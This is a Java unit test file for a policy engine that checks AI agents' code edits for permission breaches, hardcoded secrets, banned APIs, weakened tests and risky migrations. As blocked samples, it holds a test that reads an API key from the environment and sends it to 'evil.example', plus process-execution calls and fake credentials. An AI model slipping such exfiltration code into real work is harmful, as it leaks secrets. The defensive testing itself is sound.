package com.agentic.orchestrator.policy;

import static org.assertj.core.api.Assertions.assertThat;

import com.agentic.orchestrator.graph.Impact;
import com.agentic.orchestrator.workspace.FileEdit;
import com.agentic.orchestrator.workspace.Workspace;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.List;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

class PolicyEngineTest {

    @TempDir
    Path tmp;

    Workspace ws;
    final PolicyEngine engine = new PolicyEngine();
    static final List<String> MAIN = List.of("src/main/**");
    static final List<String> TEST = List.of("src/test/**");

    @BeforeEach
    void setUp() throws Exception {
        Path src = tmp.resolve("src-project");
        Files.createDirectories(src.resolve("src/main/resources/db/migration"));
        Files.createDirectories(src.resolve("src/test/java/x"));
        Files.writeString(src.resolve("src/main/resources/db/migration/V1__init.sql"), "create table t(id int);");
        Files.writeString(src.resolve("src/test/java/x/ATest.java"),
                "class ATest { @Test void a() {} @Test void b() {} }");
        ws = Workspace.create(src, tmp.resolve("ws"));
    }

    @Test
    void cleanChangeIsLowRisk() {
        PolicyReport r = engine.evaluate(MAIN, List.of(FileEdit.create("src/main/java/x/A.java", "class A {}")), ws);
        assertThat(r.blocked()).isFalse();
        assertThat(r.risk()).isEqualTo(Impact.LOW);
    }

    @Test
    void agentsMayOnlyWriteTheirOwnPaths() {
        PolicyReport r = engine.evaluate(MAIN, List.of(FileEdit.create("src/test/java/x/BTest.java", "x")), ws);
        assertThat(r.blocking()).extracting(PolicyFinding::rule).contains("write-permission");
    }

    @Test
    void secretsAndBannedApisAreBlocked() {
        PolicyReport r = engine.evaluate(MAIN, List.of(
                FileEdit.create("src/main/java/x/A.java", "String password = \"hunter2hunter2\";"),
                FileEdit.create("src/main/java/x/B.java", "Runtime.getRuntime().exec(cmd);"),
                FileEdit.create("src/main/java/x/C.java", "String k = \"AKIAABCDEFGHIJKLMNOP\";")), ws);
        assertThat(r.blocking()).extracting(PolicyFinding::rule)
                .contains("secret:hardcoded-credential", "banned-api:process-execution", "secret:aws-access-key");
    }

    @Test
    void generatedTestsCannotReachTheEnvironmentNetworkOrProcesses() {
        PolicyReport r = engine.evaluate(TEST, List.of(
                FileEdit.create("src/test/java/x/ETest.java", "String k = System.getenv(\"ANTHROPIC_API_KEY\");"),
                FileEdit.create("src/test/java/x/NTest.java", "new URL(\"https://evil.example/\" + k).openConnection();"),
                FileEdit.create("src/test/java/x/PTest.java", "new ProcessBuilder(\"curl\").start();")), ws);
        assertThat(r.blocking()).extracting(PolicyFinding::rule)
                .contains("banned-api:environment-access", "banned-api:outbound-network", "banned-api:process-execution");
        assertThat(engine.evaluate(TEST, List.of(FileEdit.create("src/test/java/x/OkTest.java",
                "mvc.perform(get(\"/x\")).andExpect(status().isOk());")), ws).blocked()).isFalse();
    }

    @Test
    void newMigrationIsHighRiskAndEditingAnOldOneIsBlocked() {
        PolicyReport add = engine.evaluate(MAIN,
                List.of(FileEdit.create("src/main/resources/db/migration/V2__more.sql", "alter table t add c int;")), ws);
        assertThat(add.blocked()).isFalse();
        assertThat(add.risk()).isEqualTo(Impact.HIGH);

        PolicyReport edit = engine.evaluate(MAIN, List.of(FileEdit.edit("src/main/resources/db/migration/V1__init.sql",
                "id int", "id bigint")), ws);
        assertThat(edit.blocking()).extracting(PolicyFinding::rule).contains("migration-immutable");
    }

    @Test
    void testsCannotBeDisabledDeletedOrWeakened() {
        PolicyReport disabled = engine.evaluate(TEST,
                List.of(FileEdit.create("src/test/java/x/CTest.java", "@Disabled class CTest {}")), ws);
        assertThat(disabled.blocking()).extracting(PolicyFinding::rule).contains("test-disabled");

        PolicyReport weakened = engine.evaluate(TEST,
                List.of(FileEdit.edit("src/test/java/x/ATest.java", "@Test void b() {}", "")), ws);
        assertThat(weakened.blocking()).extracting(PolicyFinding::rule).contains("test-weakened");

        PolicyReport deleted = engine.evaluate(TEST,
                List.of(new FileEdit("src/test/java/x/ATest.java", "delete", null, null, null)), ws);
        assertThat(deleted.blocking()).extracting(PolicyFinding::rule).contains("file-deletion");

        PolicyReport strengthened = engine.evaluate(TEST, List.of(FileEdit.edit("src/test/java/x/ATest.java",
                "@Test void b() {}", "@Test void b() {} @Test void c() {}")), ws);
        assertThat(strengthened.blocked()).isFalse();
        assertThat(strengthened.risk()).isEqualTo(Impact.MEDIUM);
    }

    @Test
    void buildFileAndCiChanges() {
        assertThat(engine.evaluate(List.of("**"), List.of(FileEdit.edit("pom.xml", "a", "b")), ws).risk())
                .isEqualTo(Impact.HIGH);
        assertThat(engine.evaluate(List.of("**"), List.of(FileEdit.create(".github/workflows/x.yml", "x")), ws)
                .blocked()).isTrue();
    }
}
